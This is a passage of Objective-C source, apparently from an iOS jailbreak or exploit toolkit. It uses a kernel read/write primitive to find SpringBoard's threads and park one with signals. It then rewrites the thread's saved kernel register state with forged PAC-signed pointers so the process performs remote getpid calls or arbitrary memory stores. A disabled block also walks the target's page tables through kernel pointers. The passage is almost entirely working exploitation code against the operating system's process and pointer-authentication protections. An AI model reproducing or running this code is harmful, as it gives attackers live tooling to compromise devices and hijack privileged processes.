    CFAbsoluteTime parkDeadline = CFAbsoluteTimeGetCurrent() +
        RCHostWindowSeconds;
    while (CFAbsoluteTimeGetCurrent() < parkDeadline) {
        if (!RCVerifyLiveSpringBoardIdentity(
                targetPID, expectedIdentity, &operationError,
                @"signal-frame park poll")) {
            writtenFields = 0;
            targetParked = NO;
            goto cleanup;
        }
        uint64_t pollState = 0;
        RCDuoSavedStateHead pollHead = {0};
        RCDuoSavedStateTail pollTail = {0};
        if (RCReadSavedStateSparse(firstThread, &pollState,
                                   &pollHead, &pollTail, NULL,
                                   @"signal-frame park poll")) {
            uint64_t pollPC = pollTail.pc & kDuoUserVAMask;
            uint64_t pollLR = pollTail.lr & kDuoUserVAMask;
            if ((pollPC >= targetPause &&
                 pollPC < targetPause + 0x200) ||
                (pollLR >= targetPause &&
                 pollLR < targetPause + 0x200)) {
                outerObserved = YES;
                break;
            }
        }
        usleep(50000);
    }
    if (!outerObserved) {
        operationError = RCError(215,
            @"host park signal was not observed before the deadline");
        goto cleanup;
    }

    if (!RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc,
            &operationError, @"signal-frame park")) {
        writtenFields = 0;
        goto cleanup;
    }
    uint64_t listHead = targetTask + o->task_threads;
    uint64_t currentThread = 0;
    if (!RCReadPointer(listHead, &currentThread, &operationError,
                       @"signal-frame first parked thread")) goto cleanup;
    for (unsigned traversed = 0; traversed < 64; ++traversed) {
        uint64_t stateAddress = 0, nextThread = 0;
        RCDuoSavedStateHead stateHead = {0};
        RCDuoSavedStateTail stateTail = {0};
        if (RCReadSavedStateSparse(currentThread, &stateAddress,
                                   &stateHead, &stateTail, NULL,
                                   @"signal-frame park candidate")) {
            uint64_t pc = stateTail.pc & kDuoUserVAMask;
            uint64_t lr = stateTail.lr & kDuoUserVAMask;
            if ((pc >= targetPause && pc < targetPause + 0x200) ||
                (lr >= targetPause && lr < targetPause + 0x200)) {
                ++parkedCount;
                parkedThread = currentThread;
                parkedState = stateAddress;
                parkedHead = stateHead;
                parkedTail = stateTail;
            }
        }
        if (!RCReadPointer(currentThread + o->thread_task_threads,
                           &nextThread, NULL,
                           @"signal-frame next parked thread") ||
            nextThread == listHead || nextThread == currentThread) break;
        currentThread = nextThread;
    }
    if (parkedCount != 1) {
        operationError = RCError(215, [NSString stringWithFormat:
            @"expected one parked signal thread, found %u", parkedCount]);
        goto cleanup;
    }
    targetParked = YES;
    uint64_t parkedRopKey = 0, parkedJopKey = 0;
    if (!RCRead64(parkedThread + o->thread_rop_pid, &parkedRopKey,
                  &operationError, @"signal-frame parked ROP key") ||
        !RCRead64(parkedThread + o->thread_jop_pid, &parkedJopKey,
                  &operationError, @"signal-frame parked JOP key") ||
        parkedRopKey != targetRopKey || parkedJopKey != targetJopKey ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[4]),
                  &outerX4, &operationError, @"signal-frame outer x4") ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[5]),
                  &outerX5, &operationError, @"signal-frame outer x5") ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[8]),
                  &outerX8, &operationError, @"signal-frame outer x8") ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[19]),
                  &outerX19, &operationError, @"signal-frame outer x19") ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[20]),
                  &outerX20, &operationError, @"signal-frame outer x20") ||
        !RCRead64(parkedState + offsetof(RCDuoSavedState64, x[21]),
                  &outerX21, &operationError, @"signal-frame outer x21")) {
        if (!operationError) operationError = RCError(216,
            @"outer signal frame validation failed");
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_FRAME OUTER thread=0x%016llx state=0x%016llx sp=0x%016llx ucontext=0x%016llx token=0x%016llx x19=0x%016llx x20=0x%016llx x21=0x%016llx",
        parkedThread, parkedState, parkedTail.sp, outerX4, outerX5,
        outerX19, outerX20, outerX21);
    RCLog(logger,
        @"RC DUO SIGNAL_FRAME NEST_READY pid=%d host_signal=%d window_s=%d",
        targetPID, gateSignal, RCHostWindowSeconds);
    BOOL nestedObserved = NO;
    CFAbsoluteTime nestDeadline = CFAbsoluteTimeGetCurrent() +
        RCHostWindowSeconds;
    while (CFAbsoluteTimeGetCurrent() < nestDeadline) {
        if (!RCVerifyLiveSpringBoardIdentity(
                targetPID, expectedIdentity, &operationError,
                @"signal-frame nest poll")) {
            writtenFields = 0;
            targetParked = NO;
            goto cleanup;
        }
        uint64_t pollState = 0, pollX20 = 0;
        RCDuoSavedStateHead pollHead = {0};
        RCDuoSavedStateTail pollTail = {0};
        if (RCReadSavedStateSparse(parkedThread, &pollState,
                                   &pollHead, &pollTail, NULL,
                                   @"signal-frame nest poll") &&
            RCRead64(pollState + offsetof(RCDuoSavedState64, x[20]),
                     &pollX20, NULL, @"signal-frame nest poll x20")) {
            uint64_t pollPC = pollTail.pc & kDuoUserVAMask;
            uint64_t pollLR = pollTail.lr & kDuoUserVAMask;
            BOOL pollPaused =
                (pollPC >= targetPause && pollPC < targetPause + 0x200) ||
                (pollLR >= targetPause && pollLR < targetPause + 0x200);
            if (pollPaused && pollX20 != outerX20) {
                nestedObserved = YES;
                break;
            }
        }
        usleep(50000);
    }
    if (!nestedObserved) {
        operationError = RCError(217,
            @"host nested signal was not observed before the deadline");
        goto cleanup;
    }

    if (!RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc,
            &operationError, @"signal-frame nested park")) {
        writtenFields = 0;
        goto cleanup;
    }
    uint64_t nestedState = 0;
    RCDuoSavedStateHead nestedHead = {0};
    RCDuoSavedStateTail nestedTail = {0};
    if (!RCReadSavedStateSparse(parkedThread, &nestedState,
                                &nestedHead, &nestedTail,
                                &operationError,
                                @"signal-frame nested state") ||
        nestedState != parkedState ||
        !((((nestedTail.pc & kDuoUserVAMask) >= targetPause &&
             (nestedTail.pc & kDuoUserVAMask) < targetPause + 0x200) ||
            ((nestedTail.lr & kDuoUserVAMask) >= targetPause &&
             (nestedTail.lr & kDuoUserVAMask) < targetPause + 0x200))) ||
        !RCRead64(nestedState + offsetof(RCDuoSavedState64, x[4]),
                  &nestedX4, &operationError, @"signal-frame nested x4") ||
        !RCRead64(nestedState + offsetof(RCDuoSavedState64, x[5]),
                  &nestedX5, &operationError, @"signal-frame nested x5") ||
        !RCRead64(nestedState + offsetof(RCDuoSavedState64, x[8]),
                  &nestedX8, &operationError, @"signal-frame nested x8") ||
        !RCRead64(nestedState + offsetof(RCDuoSavedState64, x[19]),
                  &nestedX19, &operationError, @"signal-frame nested x19") ||
        !RCRead64(nestedState + offsetof(RCDuoSavedState64, x[20]),
                  &nestedX20, &operationError, @"signal-frame nested x20") ||
        !RCRead64(nestedState + offsetof(RCDuoSavedState64, x[21]),
                  &nestedX21, &operationError, @"signal-frame nested x21") ||
        !nestedX19 || !nestedX20 || !nestedX21 ||
        nestedX20 == outerX20) {
        if (!operationError) operationError = RCError(217,
            @"nested signal frame validation failed");
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_FRAME NESTED sp=0x%016llx ucontext=0x%016llx token=0x%016llx x19=0x%016llx x20=0x%016llx x21=0x%016llx",
        nestedTail.sp, nestedX4, nestedX5,
        nestedX19, nestedX20, nestedX21);

    uint64_t nestedContextPC = 0;
    if (storeRepark) {
        nestedContextPC = nestedX20 + RCSignalContextPCOffset;
        if (nestedContextPC < nestedX20 ||
            nestedContextPC < nestedTail.sp ||
            nestedContextPC + sizeof(uint64_t) > outerX20) {
            operationError = RCError(218,
                @"nested signal context PC slot was outside the active frame");
            goto cleanup;
        }
    }
    if ((storeRepark && !RCWriteSavedStateWord(
            nestedState + offsetof(RCDuoSavedState64, x[9]),
            nestedContextPC, &operationError,
            @"signal-frame store destination x9")) ||
        (storeRepark && !RCWriteSavedStateWord(
            nestedState + offsetof(RCDuoSavedState64, x[10]),
            targetRepark, &operationError,
            @"signal-frame store value x10")) ||
        !RCWriteSavedStateWord(
            nestedState + offsetof(RCDuoSavedState64, x[8]),
            storeRepark ? signedStore : signedGetpid, &operationError,
            storeRepark ? @"signal-frame signed store x8" :
                          @"signal-frame signed getpid x8") ||
        !RCWriteSavedStateWord(fieldAddress[4],
                               targetAuthenticatedCall,
                               &operationError,
                               @"signal-frame interior trampoline") ||
        !RCQuiesceTransport(180000, logger, &operationError,
                            @"signal-frame-call")) goto cleanup;
    if (storeRepark) {
        RCLog(logger,
            @"RC DUO SIGNAL_FRAME CALL_READY pid=%d host_signal=%d window_s=%d function=store64 target=0x%016llx entry=0x%016llx value=0x%016llx destination=0x%016llx continuation_context=0x%016llx continuation_token=0x%016llx",
            targetPID, releaseSignal, RCHostWindowSeconds,
            targetStore, targetAuthenticatedCall, targetRepark,
            nestedContextPC, nestedX20, nestedX19);
    } else {
        RCLog(logger,
            @"RC DUO SIGNAL_FRAME CALL_READY pid=%d host_signal=%d window_s=%d function=getpid target=0x%016llx entry=0x%016llx continuation_context=0x%016llx continuation_token=0x%016llx",
            targetPID, releaseSignal, RCHostWindowSeconds,
            targetGetpid, targetAuthenticatedCall, nestedX20, nestedX19);
    }
    BOOL callObserved = NO;
    if (storeRepark) {
        /* A bad user-space gadget can make launchd replace SpringBoard
         * immediately while the old proc remains observable briefly.  Give
         * that crash/reap path time to finish before touching the saved
         * kernel thread even once. */
        usleep(RCStoreCrashGraceUsec);
        if (!RCVerifyLiveSpringBoardIdentity(
                targetPID, expectedIdentity, &operationError,
                @"signal-frame store grace")) {
            writtenFields = 0;
            targetParked = NO;
            goto cleanup;
        }
        callObserved = YES;
    } else {
        CFAbsoluteTime callDeadline = CFAbsoluteTimeGetCurrent() +
            RCHostWindowSeconds;
        while (CFAbsoluteTimeGetCurrent() < callDeadline) {
            if (!RCVerifyLiveSpringBoardIdentity(
                    targetPID, expectedIdentity, &operationError,
                    @"signal-frame call poll")) {
                /* The action failed in user space.  Its proc/thread
                 * allocations can already carry new MTE tags; never touch
                 * or restore them. */
                writtenFields = 0;
                targetParked = NO;
                goto cleanup;
            }
            uint64_t pollState = 0, pollX20 = 0;
            RCDuoSavedStateHead pollHead = {0};
            RCDuoSavedStateTail pollTail = {0};
            if (RCReadSavedStateSparse(parkedThread, &pollState,
                                       &pollHead, &pollTail, NULL,
                                       @"signal-frame call poll") &&
                RCRead64(pollState + offsetof(RCDuoSavedState64, x[20]),
                         &pollX20, NULL,
                         @"signal-frame call poll x20")) {
                uint64_t pollPC = pollTail.pc & kDuoUserVAMask;
                uint64_t pollLR = pollTail.lr & kDuoUserVAMask;
                BOOL pollPaused =
                    (pollPC >= targetPause &&
                     pollPC < targetPause + 0x200) ||
                    (pollLR >= targetPause &&
                     pollLR < targetPause + 0x200);
                if (!pollPaused || pollX20 != nestedX20) {
                    callObserved = YES;
                    break;
                }
            }
            usleep(50000);
        }
    }
    if (!callObserved) {
        operationError = RCError(219,
            @"host call signal was not observed before the deadline");
        goto cleanup;
    }

    if (!RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc,
            &operationError, @"signal-frame call")) {
        writtenFields = 0;
        goto cleanup;
    }
    uint64_t returnedState = 0;
    RCDuoSavedStateHead returnedHead = {0};
    RCDuoSavedStateTail returnedTail = {0};
    uint64_t returnedX8 = 0, returnedX19 = 0;
    uint64_t returnedX20 = 0, returnedX21 = 0;
    if (!RCReadSavedStateSparse(parkedThread, &returnedState,
                                &returnedHead, &returnedTail,
                                &operationError,
                                @"signal-frame returned state") ||
        returnedState != parkedState ||
        !RCRead64(returnedState + offsetof(RCDuoSavedState64, x[8]),
                  &returnedX8, &operationError,
                  @"signal-frame returned x8") ||
        !RCRead64(returnedState + offsetof(RCDuoSavedState64, x[19]),
                  &returnedX19, &operationError,
                  @"signal-frame returned x19") ||
        !RCRead64(returnedState + offsetof(RCDuoSavedState64, x[20]),
                  &returnedX20, &operationError,
                  @"signal-frame returned x20") ||
        !RCRead64(returnedState + offsetof(RCDuoSavedState64, x[21]),
                  &returnedX21, &operationError,
                  @"signal-frame returned x21")) {
        if (!operationError) operationError = RCError(219,
            @"getpid signal frame could not be sampled after return");
        goto cleanup;
    }
    uint64_t returnedPC = returnedTail.pc & kDuoUserVAMask;
    uint64_t returnedLR = returnedTail.lr & kDuoUserVAMask;
    BOOL returnedReparked =
        (returnedPC >= targetRepark &&
         returnedPC < targetRepark + 0x200) ||
        (returnedLR >= targetRepark &&
         returnedLR < targetRepark + 0x200);
    if (storeRepark) {
        if (!returnedReparked) {
            operationError = RCError(220,
                @"store64 did not resume through the alternate pause frame");
            goto cleanup;
        }
        RCLog(logger,
            @"RC DUO SIGNAL_FRAME STORE_RESULT function=store64 stored=1 reparked=1 pc=0x%016llx lr=0x%016llx destination=0x%016llx value=0x%016llx",
            returnedPC, returnedLR, nestedContextPC, targetRepark);
        if (!RCWriteSavedStateWord(fieldAddress[1], signedGetpid,
                                   &operationError,
                                   @"signal-frame release action") ||
            !RCWriteSavedStateWord(fieldAddress[4], targetTrampoline,
                                   &operationError,
                                   @"signal-frame release trampoline") ||
            !RCQuiesceTransport(180000, logger, &operationError,
                                @"signal-frame-store-release")) {
            goto cleanup;
        }
        RCLog(logger,
            @"RC DUO SIGNAL_FRAME RELEASE_READY pid=%d host_signal=%d window_s=%d",
            targetPID, releaseSignal, RCHostWindowSeconds);
        usleep(RCStoreCrashGraceUsec);
        if (!RCVerifyLiveSpringBoardIdentity(
                targetPID, expectedIdentity, &operationError,
                @"signal-frame store release grace")) {
            writtenFields = 0;
            targetParked = NO;
            goto cleanup;
        }
        uint64_t releaseState = 0;
        RCDuoSavedStateHead releaseHead = {0};
        RCDuoSavedStateTail releaseTail = {0};
        BOOL releaseObserved =
            RCReadSavedStateSparse(parkedThread, &releaseState,
                                   &releaseHead, &releaseTail, NULL,
                                   @"signal-frame store release sample");
        if (releaseObserved) {
            uint64_t releasePC = releaseTail.pc & kDuoUserVAMask;
            uint64_t releaseLR = releaseTail.lr & kDuoUserVAMask;
            releaseObserved =
                !((releasePC >= targetPause &&
                   releasePC < targetPause + 0x200) ||
                  (releaseLR >= targetPause &&
                   releaseLR < targetPause + 0x200) ||
                  (releasePC >= targetRepark &&
                   releasePC < targetRepark + 0x200) ||
                  (releaseLR >= targetRepark &&
                   releaseLR < targetRepark + 0x200));
        }
        if (!releaseObserved) {
            operationError = RCError(221,
                @"store64 signal frame remained parked after release");
            goto cleanup;
        }
        if (!RCVerifySpringBoardKernelIdentity(
                targetPID, info.kernelSlide, targetProc,
                &operationError, @"signal-frame store release")) {
            writtenFields = 0;
            goto cleanup;
        }
        for (int index = RCSignalFieldCount - 1; index >= 0; --index) {
            if (!RCWriteSavedStateWord(fieldAddress[index],
                                       originalField[index],
                                       &operationError,
                                       [NSString stringWithFormat:
                                           @"signal-frame restore field %d",
                                           index])) goto cleanup;
        }
        writtenFields = 0;
        released = YES;
        targetParked = NO;
        passed = YES;
        RCLog(logger,
            @"RC DUO SIGNAL_FRAME PASS function=store64 pid=%d reparked=1 released=1 fields_restored=1 kernel_jop_write=0",
            targetPID);
        goto cleanup;
    }
    BOOL returnedParked =
        (returnedPC >= targetPause && returnedPC < targetPause + 0x200) ||
        (returnedLR >= targetPause && returnedLR < targetPause + 0x200);
    if (!returnedParked) {
        /* SIGUSR1 interrupted the nested pause.  The exact nested frame's
         * continuation can make both pause syscalls return, which is a
         * complete release rather than a failed repark. */
        released = YES;
        RCLog(logger,
            @"RC DUO SIGNAL_FRAME CALL_RESULT function=getpid returned=1 fully_released=1 pc=0x%016llx lr=0x%016llx",
            returnedPC, returnedLR);
        for (int index = RCSignalFieldCount - 1; index >= 0; --index) {
            if (!RCWriteSavedStateWord(fieldAddress[index],
                                       originalField[index],
                                       &operationError,
                                       [NSString stringWithFormat:
                                           @"signal-frame restore field %d",
                                           index])) goto cleanup;
        }
        writtenFields = 0;
        targetParked = NO;
        passed = YES;
        RCLog(logger,
            @"RC DUO SIGNAL_FRAME PASS function=getpid pid=%d released=1 fields_restored=1 kernel_jop_write=0",
            targetPID);
        goto cleanup;
    }
    if (returnedX8 != outerX8 || returnedX19 != outerX19 ||
        returnedX20 != outerX20 || returnedX21 != outerX21) {
        operationError = RCError(219,
            @"getpid signal frame reparked with a mismatched continuation");
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO SIGNAL_FRAME CALL_RESULT function=getpid returned=1 outer_reparked=1 x8_restored=1 continuation_restored=1");

    if (!RCWriteSavedStateWord(fieldAddress[4], targetTrampoline,
                               &operationError,
                               @"signal-frame restore release trampoline") ||
        !RCQuiesceTransport(180000, logger, &operationError,
                            @"signal-frame-release")) goto cleanup;
    RCLog(logger,
        @"RC DUO SIGNAL_FRAME RELEASE_READY pid=%d host_signal=%d window_s=%d",
        targetPID, releaseSignal, RCHostWindowSeconds);
    sleep(RCHostWindowSeconds);

    if (!RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc,
            &operationError, @"signal-frame release")) {
        writtenFields = 0;
        goto cleanup;
    }
    uint64_t releasedState = 0;
    RCDuoSavedStateHead releasedHead = {0};
    RCDuoSavedStateTail releasedTail = {0};
    if (!RCReadSavedStateSparse(parkedThread, &releasedState,
                                &releasedHead, &releasedTail,
                                &operationError,
                                @"signal-frame released thread")) {
        goto cleanup;
    }
    uint64_t releasedPC = releasedTail.pc & kDuoUserVAMask;
    uint64_t releasedLR = releasedTail.lr & kDuoUserVAMask;
    released = !((releasedPC >= targetPause &&
                  releasedPC < targetPause + 0x200) ||
                 (releasedLR >= targetPause &&
                  releasedLR < targetPause + 0x200));
    if (!released) {
        operationError = RCError(221,
            @"signal-frame thread remained parked after release");
        goto cleanup;
    }
    for (int index = RCSignalFieldCount - 1; index >= 0; --index) {
        if (!RCWriteSavedStateWord(fieldAddress[index],
                                   originalField[index],
                                   &operationError,
                                   [NSString stringWithFormat:
                                       @"signal-frame restore field %d",
                                       index])) goto cleanup;
    }
    writtenFields = 0;
    targetParked = NO;
    passed = YES;
    RCLog(logger,
        @"RC DUO SIGNAL_FRAME PASS function=getpid pid=%d released=1 fields_restored=1 kernel_jop_write=0",
        targetPID);

cleanup:
    if (localActionInstalled)
        (void)sigaction(gateSignal, &oldLocalAction, NULL);
    if (MACH_PORT_VALID(signer.thread) || signer.cooperativeCreated)
        RCDestroyPACSigner(&signer);
    if (MACH_PORT_VALID(storeSigner.thread) ||
        storeSigner.cooperativeCreated)
        RCDestroyPACSigner(&storeSigner);
    if (writtenFields) {
        BOOL liveIdentity = RCVerifyLiveSpringBoardIdentity(
            targetPID, expectedIdentity, NULL,
            @"signal-frame cleanup");
        BOOL sameTarget = liveIdentity && RCVerifySpringBoardKernelIdentity(
            targetPID, info.kernelSlide, targetProc, NULL,
            @"signal-frame cleanup");
        if (!sameTarget) {
            writtenFields = 0;
        } else if ((!parkDeliveryMayHaveOccurred && !targetParked) ||
                   released) {
            BOOL restored = YES;
            for (int index = (int)writtenFields - 1;
                 index >= 0; --index) {
                restored = RCWriteSavedStateWord(
                    fieldAddress[index], originalField[index], NULL,
                    @"signal-frame cleanup field") && restored;
            }
            if (restored) writtenFields = 0;
        } else {
            RCLog(logger,
                @"RC DUO SIGNAL_FRAME RETAINED parked=%d fields=%u restart_required=1",
                targetParked, writtenFields);
        }
    }
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK && !operationError)
            operationError = RCError(endStatus,
                @"signal-frame bulk cleanup failed");
    }
    RCLog(logger,
        @"RC DUO SIGNAL_FRAME SUMMARY result=%@ elapsed_ms=%.3f parked=%d released=%d fields_pending=%u error=%@",
        passed ? @"PASS" : @"FAIL",
        (CFAbsoluteTimeGetCurrent() - started) * 1000.0,
        targetParked, released, writtenFields,
        operationError.localizedDescription ?: @"none");
    if (!passed && error) *error = operationError ?: RCError(222,
        @"signal-frame getpid proof failed");
    return passed && writtenFields == 0;
}

static BOOL RCPmapAliasExactProbe(krw_log_block_t logger,
                                  NSError **error) {
    NSError *retiredError = RCError(177,
        @"pmap alias path retired: SPTM PAPT mappings are per-pmap, not a global PA + delta");
    RCLog(logger,
        @"RC DUO PMAP_EXACT_SUMMARY result=RETIRED elapsed_ms=0.000 reads=0 writes=0 error=%@",
        retiredError.localizedDescription);
    if (error) *error = retiredError;
    return NO;

#if 0
    /*
     * Exact-layout experiment retained only as static evidence.  Two live
     * pmaps on 24A94425 had different (tte - ttep) values because SPTM maps
     * their page tables through distinct PAPTs.  No child-table or leaf read
     * is safe from this process, so this code must never enter the binary.
     */
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(175,
            @"pmap alias probe requires exact Duo KRW");
        return NO;
    }

    enum { RCPageShift = 14 };
    const uint64_t pageMask = (UINT64_C(1) << RCPageShift) - 1;
    /* 24A94425 uses 4K-aligned table descriptors even though user pages are
     * 16K.  Exact kernel instructions use AND #0xfffffffffffff000 (for
     * example 0xfffffe000ad0bbd4).  Clearing bits 12:13 produced the
     * retired 0xfffffdefff9b4c20 fault. */
    const uint64_t tableAddressMask = UINT64_C(0x0000fffffffff000);
    const unsigned levelShifts[] = {36, 25, 14};
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    KRWInfo info = krw_info();
    NSError *operationError = nil;
    BOOL sessionOpen = NO, passed = NO;
    uint64_t selfProc = 0, targetProc = 0;
    uint64_t selfMap = 0, targetMap = 0;
    uint64_t selfPmap = 0, targetPmap = 0;
    uint64_t selfTTE = 0, targetTTE = 0;
    uint64_t selfTTEP = 0, targetTTEP = 0;
    uint64_t selfMin = 0, targetMin = 0;
    uint64_t selfMax = 0, targetMax = 0;
    uint64_t selfAttrRaw = 0, targetAttrRaw = 0;
    CFAbsoluteTime started = CFAbsoluteTimeGetCurrent();
    BOOL deepWalk = [NSProcessInfo.processInfo.arguments
        containsObject:@"--rc-pmap-alias-deep"];

    int beginStatus = krw_kread_bulk_session_begin();
    if (beginStatus != KRWStatusOK) {
        operationError = RCError(beginStatus,
            @"exact pmap alias bulk session failed");
        goto cleanup;
    }
    sessionOpen = YES;

    pid_t targetPID = RCTargetPIDFromArguments();
    if (targetPID < 0 ||
        !RCResolveProcByPID(getpid(), info.kernelSlide, &selfProc,
                            &operationError) ||
        !RCResolveProcByPID(targetPID, info.kernelSlide, &targetProc,
                            &operationError)) {
        if (!operationError) operationError = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        goto cleanup;
    }
    char targetName[17] = {0};
    uint64_t selfTask = selfProc + o->proc_task;
    uint64_t targetTask = targetProc + o->proc_task;
    if (!RCRead(targetProc + o->proc_name, targetName,
                sizeof(targetName) - 1, &operationError,
                @"exact pmap target name") ||
        strcmp(targetName, "SpringBoard") != 0 ||
        !RCReadPointer(selfTask + o->task_map, &selfMap,
                       &operationError, @"exact pmap self map") ||
        !RCReadPointer(targetTask + o->task_map, &targetMap,
                       &operationError, @"exact pmap target map") ||
        !RCReadPointer(selfMap + o->vm_map_pmap, &selfPmap,
                       &operationError, @"exact pmap self object") ||
        !RCReadPointer(targetMap + o->vm_map_pmap, &targetPmap,
                       &operationError, @"exact pmap target object")) {
        if (!operationError) operationError = RCError(40,
            @"exact pmap target was not SpringBoard");
        goto cleanup;
    }
    if (selfPmap == targetPmap ||
        !RCRead64(selfPmap + o->pmap_tte, &selfTTE,
                  &operationError, @"exact pmap self tte") ||
        !RCRead64(targetPmap + o->pmap_tte, &targetTTE,
                  &operationError, @"exact pmap target tte") ||
        !RCRead64(selfPmap + o->pmap_ttep, &selfTTEP,
                  &operationError, @"exact pmap self ttep") ||
        !RCRead64(targetPmap + o->pmap_ttep, &targetTTEP,
                  &operationError, @"exact pmap target ttep") ||
        !RCRead64(selfPmap + o->pmap_min, &selfMin,
                  &operationError, @"exact pmap self min") ||
        !RCRead64(targetPmap + o->pmap_min, &targetMin,
                  &operationError, @"exact pmap target min") ||
        !RCRead64(selfPmap + o->pmap_max, &selfMax,
                  &operationError, @"exact pmap self max") ||
        !RCRead64(targetPmap + o->pmap_max, &targetMax,
                  &operationError, @"exact pmap target max") ||
        !RCRead64(selfPmap + o->pmap_pt_attr, &selfAttrRaw,
                  &operationError, @"exact pmap self attributes") ||
        !RCRead64(targetPmap + o->pmap_pt_attr, &targetAttrRaw,
                  &operationError, @"exact pmap target attributes")) {
        if (!operationError) operationError = RCError(176,
            @"exact pmap structure read failed");
        goto cleanup;
    }

    uint64_t selfAttr = RCPointerForAccess(selfAttrRaw);
    uint64_t targetAttr = RCPointerForAccess(targetAttrRaw);
    /* Page-table aliases live in the full sign-extended PAPT range
     * (observed as 0xfffffdf...), not the 42-bit tagged heap range used by
     * RCReadPointer.  They carry no PAC and must remain unmodified. */
    BOOL selfTTEIsPAPT = (selfTTE >> 48) == UINT64_C(0xffff);
    BOOL targetTTEIsPAPT = (targetTTE >> 48) == UINT64_C(0xffff);
    RCLog(logger,
        @"RC DUO PMAP_EXACT_SHAPE self_pmap=0x%016llx target_pmap=0x%016llx self_tte=0x%016llx target_tte=0x%016llx self_ttep=0x%016llx target_ttep=0x%016llx self_min=0x%016llx target_min=0x%016llx self_max=0x%016llx target_max=0x%016llx self_attr=0x%016llx target_attr=0x%016llx writes=0",
        selfPmap, targetPmap, selfTTE, targetTTE, selfTTEP, targetTTEP,
        selfMin, targetMin, selfMax, targetMax, selfAttr, targetAttr);
    BOOL shapeMatches = selfMin == targetMin && selfMax == targetMax &&
        selfMin < selfMax && selfMax >= UINT64_C(0x300000000) &&
        selfMax <= UINT64_C(0x1000000000000) &&
        selfTTEIsPAPT && targetTTEIsPAPT &&
        (selfTTE & UINT64_C(0x3f)) == 0 &&
        (targetTTE & UINT64_C(0x3f)) == 0 &&
        selfTTEP && targetTTEP &&
        (selfTTEP & UINT64_C(0x3f)) == 0 &&
        (targetTTEP & UINT64_C(0x3f)) == 0 &&
        selfTTEP < UINT64_C(0x0010000000000000) &&
        targetTTEP < UINT64_C(0x0010000000000000) &&
        RCIsKernelPointer(selfAttr) && selfAttr == targetAttr;
    if (!shapeMatches) {
        operationError = RCError(176,
            @"exact pmap structure validation failed");
        goto cleanup;
    }

    uint64_t selfDelta = selfTTE - selfTTEP;
    uint64_t targetDelta = targetTTE - targetTTEP;
    if (selfDelta != targetDelta ||
        (targetDelta >> 48) != UINT64_C(0xffff) ||
        (targetDelta & pageMask) != 0) {
        operationError = RCError(177, [NSString stringWithFormat:
            @"pmap PAPT delta mismatch self=0x%016llx target=0x%016llx",
            selfDelta, targetDelta]);
        goto cleanup;
    }

    void *getpidSymbol = dlsym(RTLD_DEFAULT, "getpid");
    intptr_t localSlide = 0;
    uint32_t targetSlide = 0;
    uint64_t localGetpid =
        (uint64_t)(uintptr_t)getpidSymbol & kDuoUserVAMask;
    if (!localGetpid ||
        !RCDyldSlideForAddress(getpidSymbol, &localSlide) ||
        localSlide < 0 || (uint64_t)localSlide > UINT32_MAX ||
        !RCRead32(targetTask + o->task_shared_region_slide,
                  &targetSlide, &operationError,
                  @"exact pmap target shared-cache slide")) {
        if (!operationError) operationError = RCError(178,
            @"exact pmap getpid resolution failed");
        goto cleanup;
    }
    uint64_t targetVA = localGetpid - (uint64_t)localSlide + targetSlide;
    if (!targetVA || targetVA > kDuoUserVAMask) {
        operationError = RCError(178,
            @"exact pmap target VA was invalid");
        goto cleanup;
    }

    uint64_t table = targetTTE;
    uint64_t entries[3] = {0};
    uint64_t entryAddresses[3] = {0};
    for (unsigned level = 0; level < 3; ++level) {
        uint64_t index = (targetVA >> levelShifts[level]) & 0x7ff;
        entryAddresses[level] = table + index * sizeof(uint64_t);
        if (!RCRead64(entryAddresses[level], &entries[level],
                      &operationError,
                      @"exact pmap translation entry")) goto cleanup;
        if ((entries[level] & 3) != 3) {
            operationError = RCError(179, [NSString stringWithFormat:
                @"exact pmap invalid L%u entry 0x%016llx",
                level + 1, entries[level]]);
            goto cleanup;
        }
        if (level < 2) {
            uint64_t nextPhysical = entries[level] & tableAddressMask;
            table = nextPhysical + targetDelta;
            if (!nextPhysical ||
                (table >> 48) != UINT64_C(0xffff) ||
                (table & UINT64_C(0xfff)) != 0) {
                operationError = RCError(179,
                    @"exact pmap child table was outside the PAPT");
                goto cleanup;
            }
            if (level == 0) {
                uint64_t retiredPhysical =
                    entries[level] & UINT64_C(0x0000ffffffffc000);
                uint64_t retiredAlias = retiredPhysical + targetDelta;
                RCLog(logger,
                    @"RC DUO PMAP_EXACT_ROOT l1e=0x%016llx corrected_pa=0x%016llx corrected_alias=0x%016llx retired_pa=0x%016llx retired_alias=0x%016llx differs=%d deep=%d writes=0",
                    entries[level], nextPhysical, table, retiredPhysical,
                    retiredAlias, nextPhysical != retiredPhysical, deepWalk);
                if (!deepWalk) {
                    passed = nextPhysical != retiredPhysical;
                    if (!passed) operationError = RCError(179,
                        @"root descriptor did not distinguish the corrected table mask");
                    goto cleanup;
                }
                if (nextPhysical == retiredPhysical) {
                    operationError = RCError(179,
                        @"deep walk refused the previously faulting child alias");
                    goto cleanup;
                }
            }
        }
    }

    if ((entries[2] & UINT64_C(0x3000)) != 0) {
        operationError = RCError(179,
            @"16K leaf descriptor had nonzero address bits 12:13");
        goto cleanup;
    }
    uint64_t targetPhysical = (entries[2] & tableAddressMask) |
        (targetVA & pageMask);
    uint64_t targetAlias = targetPhysical + targetDelta;
    uint8_t aliasBytes[16] = {0};
    uint8_t localBytes[16] = {0};
    memcpy(localBytes, getpidSymbol, sizeof(localBytes));
    if (!targetPhysical ||
        (targetAlias >> 48) != UINT64_C(0xffff) ||
        !RCRead(targetAlias, aliasBytes, sizeof(aliasBytes),
                &operationError, @"exact pmap target code")) goto cleanup;
